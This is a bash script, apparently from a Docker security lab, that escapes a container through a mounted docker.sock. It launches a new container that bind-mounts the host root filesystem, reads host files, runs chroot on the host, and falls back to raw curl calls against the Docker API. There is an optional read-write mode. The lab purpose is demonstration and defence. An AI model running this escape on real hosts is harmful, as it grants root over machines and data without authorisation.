#!/usr/bin/env bash
# =============================================================================
#  04b — ESCAPE via a mounted Docker socket (Pillar 3, path B).
#  A container with /var/run/docker.sock starts a NEW container that mounts the
#  host root fs READ-ONLY and reads the synthetic host marker -> proves host
#  reach. Non-destructive. LAB ONLY.
#       sh escape-docker-sock.sh           # read-only proof
#       sh escape-docker-sock.sh --write   # also drop a host marker (rw)
#  Run INSIDE dsl-socket (image docker:27-cli, socket mounted).
# =============================================================================
WRITE=0; [ "${1:-}" = "--write" ] && WRITE=1
SOCK=/var/run/docker.sock
IMG=ubuntu:22.04
RESULT="INCONCLUSIVE"
MARKER="DOCKER-SEC-LAB host proof"
[ -S "$SOCK" ] || { echo "no $SOCK mounted — wrong container"; echo "RESULT: NOT_APPLICABLE"; exit 1; }

echo "[escape] docker.sock present. Launching a host-mounting container via the daemon..."
mode_ro=":ro"; [ "$WRITE" = 1 ] && mode_ro=""   # read-only unless --write

if command -v docker >/dev/null 2>&1; then
  out=$(docker -H "unix://$SOCK" run --rm -v "/:/host$mode_ro" "$IMG" \
    sh -c 'echo "host hostname: $(cat /host/etc/hostname 2>/dev/null)"; echo "host marker:"; cat /host/root/HOST_PROOF.txt 2>/dev/null; echo "exec as: $(chroot /host id 2>/dev/null)"' 2>&1)
  rc=$?
else
  echo "docker CLI absent — using curl against the socket"
  payload='{"Image":"'"$IMG"'","Tty":true,"Cmd":["/bin/sh","-c","cat /host/root/HOST_PROOF.txt 2>/dev/null; chroot /host id 2>/dev/null"],"HostConfig":{"Binds":["/:/host'"$mode_ro"'"]}}'
  id=$(curl -s --unix-socket "$SOCK" -H 'Content-Type: application/json' -d "$payload" http://x/containers/create | sed -n 's/.*"Id":"\([a-f0-9]*\)".*/\1/p')
  if [ -n "$id" ]; then
    curl -s --unix-socket "$SOCK" -X POST "http://x/containers/$id/start" >/dev/null
    curl -s --unix-socket "$SOCK" -X POST "http://x/containers/$id/wait" >/dev/null
    out=$(curl -s --unix-socket "$SOCK" "http://x/containers/$id/logs?stdout=1&stderr=1"); rc=0
    curl -s --unix-socket "$SOCK" -X DELETE "http://x/containers/$id" >/dev/null
  else out="container create failed"; rc=1; fi
fi

echo "---------------- HOST PROOF ----------------"
echo "$out"
echo "--------------------------------------------"
if [ $rc -eq 0 ] && printf '%s' "$out" | grep -q "$MARKER"; then
  RESULT="SUCCESS"
  echo "[escape] ESCAPE $RESULT: a mounted docker.sock == root on the host."
else
  echo "[escape] could not confirm the host marker -> $RESULT (check daemon/image/perm)."
fi
echo "RESULT: $RESULT"
